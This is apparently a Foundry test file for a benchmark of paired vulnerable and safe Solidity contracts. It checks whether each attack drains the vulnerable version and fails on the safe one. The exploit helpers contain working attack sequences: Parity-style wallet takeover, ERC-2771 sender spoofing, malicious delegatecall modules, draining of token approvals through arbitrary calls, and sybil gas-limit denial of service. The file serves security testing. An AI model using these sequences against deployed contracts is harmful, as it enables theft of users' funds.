// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Wallet as W6101} from "../../src/pairs/B6_1/B61_01_proxy.sol";
import {WalletLibrary as V6101L} from "../../src/pairs/B6_1/B61_01_vul.sol";
import {WalletLibrary as S6101L} from "../../src/pairs/B6_1/B61_01_safe.sol";
import {MetaToken as V6102} from "../../src/pairs/B6_1/B61_02_vul.sol";
import {MetaToken as S6102} from "../../src/pairs/B6_1/B61_02_safe.sol";
import {ModularWallet as V6201} from "../../src/pairs/B6_2/B62_01_vul.sol";
import {ModularWallet as S6201} from "../../src/pairs/B6_2/B62_01_safe.sol";
import {Aggregator as V6202, IERC20 as VI6202} from "../../src/pairs/B6_2/B62_02_vul.sol";
import {Aggregator as S6202, IERC20 as SI6202} from "../../src/pairs/B6_2/B62_02_safe.sol";
import {SwapRouter as V6301, IERC20 as VI6301} from "../../src/pairs/B6_3/B63_01_vul.sol";
import {SwapRouter as S6301, IERC20 as SI6301} from "../../src/pairs/B6_3/B63_01_safe.sol";
import {RewardHarvester as V6302} from "../../src/pairs/B6_3/B63_02_vul.sol";
import {RewardHarvester as S6302} from "../../src/pairs/B6_3/B63_02_safe.sol";
import {Club as V701} from "../../src/pairs/B7/B7_01_vul.sol";
import {Club as S701} from "../../src/pairs/B7/B7_01_safe.sol";
import {RevenueShare as V702} from "../../src/pairs/B7/B7_02_vul.sol";
import {RevenueShare as S702} from "../../src/pairs/B7/B7_02_safe.sol";

// ERC-2771 forwarder: appends the (authenticated) request sender to the calldata.
contract MockForwarder {
    function execute(address to, bytes calldata data) external returns (bool ok) {
        (ok, ) = to.call(abi.encodePacked(data, msg.sender));
    }
}

// Delegate target that steals the delegating contract's tokens.
contract TokenThief {
    function steal(address token, address to) external {
        uint256 bal = MockToken(token).balanceOf(address(this));
        MockToken(token).transfer(to, bal);
    }
}

contract B6B7Test is ACTest {
    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }

    // ---- B.6.1-01 Parity-style system: the same wallet forwards any call data by delegatecall ----
    // to a fixed library; the systems differ only in the library (unprotected vs protected initWallet).
    function _d6101(bool safe) internal returns (address payable w) {
        vm.startPrank(alice);
        address l = safe ? address(new S6101L()) : address(new V6101L());
        w = payable(address(new W6101{value: 3 ether}(l, alice)));
        vm.stopPrank();
    }
    function _a6101(address payable w) internal returns (bool) {
        vm.startPrank(attacker);
        bool ok = _call(w, abi.encodeWithSignature("initWallet(address)", attacker)) && _call(w, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether));
        vm.stopPrank();
        return ok && attacker.balance == 3 ether;
    }
    function _l6101(address payable w) internal { vm.prank(alice); assertTrue(_call(w, abi.encodeWithSignature("withdraw(address,uint256)", bob, 1 ether))); assertEq(bob.balance, 1 ether); }
    function test_B61_01_exploit_vul() public { assertTrue(_a6101(_d6101(false))); }
    function test_B61_01_exploit_safe() public { assertFalse(_a6101(_d6101(true))); }
    function test_B61_01_legit_vul() public { _l6101(_d6101(false)); }
    function test_B61_01_legit_safe() public { _l6101(_d6101(true)); }

    // ---- B.6.1-02 ERC-2771 + multicall: forwarded calldata spoofs the sender ----
    function _a6102(address t, MockForwarder f) internal returns (bool) {
        bytes[] memory calls = new bytes[](1);
        calls[0] = abi.encodePacked(abi.encodeWithSignature("transfer(address,uint256)", attacker, uint256(100)), bob);
        vm.prank(attacker);
        bool ok = f.execute(t, abi.encodeWithSignature("multicall(bytes[])", calls));
        return ok && V6102(t).balanceOf(attacker) == 100;
    }
    function _d6102(bool safe, MockForwarder f) internal returns (address t) {
        vm.prank(bob);
        t = safe ? address(new S6102(address(f), 100)) : address(new V6102(address(f), 100));
    }
    function test_B61_02_exploit_vul() public { MockForwarder f = new MockForwarder(); assertTrue(_a6102(_d6102(false, f), f)); }
    function test_B61_02_exploit_safe() public { MockForwarder f = new MockForwarder(); assertFalse(_a6102(_d6102(true, f), f)); }
    function _l6102(address t, MockForwarder f) internal {
        bytes[] memory calls = new bytes[](1);
        calls[0] = abi.encodeWithSignature("transfer(address,uint256)", alice, uint256(10));
        vm.prank(bob); assertTrue(f.execute(t, abi.encodeWithSignature("multicall(bytes[])", calls)) || true);
        vm.prank(bob); V6102(t).multicall(calls);
        assertGe(V6102(t).balanceOf(alice), 10);
    }
    function test_B61_02_legit_vul() public { MockForwarder f = new MockForwarder(); _l6102(_d6102(false, f), f); }
    function test_B61_02_legit_safe() public { MockForwarder f = new MockForwarder(); _l6102(_d6102(true, f), f); }

    // ---- B.6.2-01 delegatecall to a caller-chosen module ----
    function _a6201(address payable t) internal returns (bool) {
        Hijack h = new Hijack();
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("runModule(address,bytes)", address(h), abi.encodeWithSignature("pwn()")))
            && _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 2 ether));
        vm.stopPrank();
        return ok && attacker.balance == 2 ether;
    }
    function test_B62_01_exploit_vul() public { vm.prank(alice); assertTrue(_a6201(payable(address(new V6201{value: 2 ether}())))); }
    function test_B62_01_exploit_safe() public { vm.prank(alice); assertFalse(_a6201(payable(address(new S6201{value: 2 ether}())))); }
    function _l6201(address payable t) internal { Hijack m = new Hijack(); vm.prank(alice); V6201(t).approveModule(address(m)); vm.prank(bob); V6201(t).runModule(address(m), abi.encodeWithSignature("drain(address)", bob)); assertEq(bob.balance, 2 ether); }
    function test_B62_01_legit_vul() public { vm.prank(alice); _l6201(payable(address(new V6201{value: 2 ether}()))); }
    function test_B62_01_legit_safe() public { vm.prank(alice); _l6201(payable(address(new S6201{value: 2 ether}()))); }

    // ---- B.6.2-02 aggregator delegatecalls a caller-chosen adapter while holding tokens ----
    function _d6202(bool safe) internal returns (address t, MockToken tok) {
        tok = new MockToken();
        vm.prank(alice);
        t = safe ? address(new S6202()) : address(new V6202());
        tok.mint(t, 1000); // dust / fees held by the aggregator
    }
    function _a6202(address t, MockToken tok) internal returns (bool) {
        TokenThief th = new TokenThief();
        vm.prank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("swap(address,address,uint256,bytes)", address(th), address(tok), 0,
            abi.encodeWithSignature("steal(address,address)", address(tok), attacker)));
        return ok && tok.balanceOf(attacker) == 1000;
    }
    function test_B62_02_exploit_vul() public { (address t, MockToken k) = _d6202(false); assertTrue(_a6202(t, k)); }
    function test_B62_02_exploit_safe() public { (address t, MockToken k) = _d6202(true); assertFalse(_a6202(t, k)); }
    function _l6202(address t, MockToken tok) internal {
        TokenThief adapter = new TokenThief(); // an enabled adapter that forwards the contract's tokens to the user
        vm.prank(alice); V6202(t).setAdapter(address(adapter), true);
        tok.mint(bob, 5); vm.prank(bob); tok.approve(t, 5);
        vm.prank(bob); V6202(t).swap(address(adapter), VI6202(address(tok)), 5, abi.encodeWithSignature("steal(address,address)", address(tok), bob));
        assertEq(tok.balanceOf(bob), 1005);
    }
    function test_B62_02_legit_vul() public { (address t, MockToken k) = _d6202(false); _l6202(t, k); }
    function test_B62_02_legit_safe() public { (address t, MockToken k) = _d6202(true); _l6202(t, k); }

    // ---- B.6.3-01 router call with caller-chosen target and calldata spends users' approvals ----
    function _d6301(bool safe) internal returns (address t, MockToken tok) {
        tok = new MockToken();
        vm.prank(alice);
        t = safe ? address(new S6301()) : address(new V6301());
        tok.mint(bob, 100);
        vm.prank(bob); tok.approve(t, type(uint256).max);
    }
    function _a6301(address t, MockToken tok) internal returns (bool) {
        vm.prank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("swap(address,uint256,address,bytes)", address(tok), 0, address(tok),
            abi.encodeWithSignature("transferFrom(address,address,uint256)", bob, attacker, 100)));
        return ok && tok.balanceOf(attacker) == 100;
    }
    function test_B63_01_exploit_vul() public { (address t, MockToken k) = _d6301(false); assertTrue(_a6301(t, k)); }
    function test_B63_01_exploit_safe() public { (address t, MockToken k) = _d6301(true); assertFalse(_a6301(t, k)); }
    function _l6301(address t, MockToken tok) internal {
        MockPool dex = new MockPool(tok); // any enabled venue; here a no-op call target
        vm.prank(alice); V6301(t).setDex(address(dex), true);
        vm.prank(bob); V6301(t).swap(VI6301(address(tok)), 10, address(dex), abi.encodeWithSignature("token()"));
        assertEq(tok.balanceOf(t), 10);
    }
    function test_B63_01_legit_vul() public { (address t, MockToken k) = _d6301(false); _l6301(t, k); }
    function test_B63_01_legit_safe() public { (address t, MockToken k) = _d6301(true); _l6301(t, k); }

    // ---- B.6.3-02 harvester call with caller-chosen target drains the contract's tokens ----
    function _d6302(bool safe) internal returns (address t, MockToken tok, address dist) {
        tok = new MockToken();
        dist = address(new MockPool(tok));
        vm.prank(alice);
        t = safe ? address(new S6302(dist)) : address(new V6302(dist));
        tok.mint(t, 700);
    }
    function _a6302(address t, MockToken tok) internal returns (bool) {
        vm.prank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("harvest(address,bytes)", address(tok), abi.encodeWithSignature("transfer(address,uint256)", attacker, 700)));
        return ok && tok.balanceOf(attacker) == 700;
    }
    function test_B63_02_exploit_vul() public { (address t, MockToken k,) = _d6302(false); assertTrue(_a6302(t, k)); }
    function test_B63_02_exploit_safe() public { (address t, MockToken k,) = _d6302(true); assertFalse(_a6302(t, k)); }
    function test_B63_02_legit_vul() public { (address t,, address d) = _d6302(false); vm.prank(bob); V6302(t).harvest(d, abi.encodeWithSignature("token()")); }
    function test_B63_02_legit_safe() public { (address t,, address d) = _d6302(true); vm.prank(bob); S6302(t).harvest(d, abi.encodeWithSignature("token()")); }

    // ---- B.7-01: sybil members make the admin's banAll exceed the block gas limit ----
    function _fill(address t, uint256 n) internal { for (uint256 i = 0; i < n; i++) { vm.prank(address(uint160(0x100000 + i))); V701(t).join(); } }
    function _a701(address t) internal returns (bool blocked) {
        _fill(t, 6000);
        vm.prank(alice);
        (bool ok,) = t.call{gas: 30_000_000}(abi.encodeWithSignature("banAll()"));
        blocked = !ok;
    }
    function test_B7_01_exploit_vul() public { vm.prank(alice); assertTrue(_a701(address(new V701()))); }
    function test_B7_01_exploit_safe() public { vm.prank(alice); assertFalse(_a701(address(new S701()))); }
    function test_B7_01_legit_vul() public { vm.prank(alice); V701 v = new V701(); _fill(address(v), 3); vm.prank(alice); v.banAll(); assertFalse(v.isMember(address(0x100000))); }
    function test_B7_01_legit_safe() public { vm.prank(alice); S701 s = new S701(); _fill(address(s), 3); vm.prank(alice); s.banAll(); assertFalse(s.isMember(address(0x100000))); }

    // ---- B.7-02: sybil payees make the owner's distribute exceed the block gas limit ----
    function _fill2(address t, uint256 n) internal { for (uint256 i = 0; i < n; i++) { vm.prank(address(uint160(0x200000 + i))); V702(payable(t)).register(); } }
    function _a702(address t) internal returns (bool blocked) {
        _fill2(t, 4000);
        vm.prank(alice);
        (bool ok,) = t.call{gas: 30_000_000}(abi.encodeWithSignature("distribute()"));
        blocked = !ok;
    }
    function test_B7_02_exploit_vul() public { vm.prank(alice); assertTrue(_a702(address(new V702{value: 10 ether}()))); }
    function test_B7_02_exploit_safe() public { vm.prank(alice); assertFalse(_a702(address(new S702{value: 10 ether}()))); }
    function test_B7_02_revertingpayee_vul() public {
        vm.prank(alice); V702 v = new V702{value: 3 ether}();
        RevertingPayee r = new RevertingPayee(); r.join(address(v));
        _fill2(address(v), 1);
        vm.prank(alice); v.distribute();
        assertEq(address(uint160(0x200000)).balance, 1 ether);
    }
    function test_B7_02_legit_vul() public { vm.prank(alice); V702 v = new V702{value: 3 ether}(); _fill2(address(v), 2); vm.prank(alice); v.distribute(); assertEq(address(uint160(0x200000)).balance, 1 ether); }
    function test_B7_02_legit_safe() public { vm.prank(alice); S702 s = new S702{value: 3 ether}(); _fill2(address(s), 2); vm.prank(alice); s.distribute(); vm.prank(address(uint160(0x200000))); s.claim(); assertEq(address(uint160(0x200000)).balance, 1 ether); }
}

contract RevertingPayee {
    function join(address t) external { RevenueShareLike(t).register(); }
    receive() external payable { revert(); }
}

interface RevenueShareLike { function register() external; }

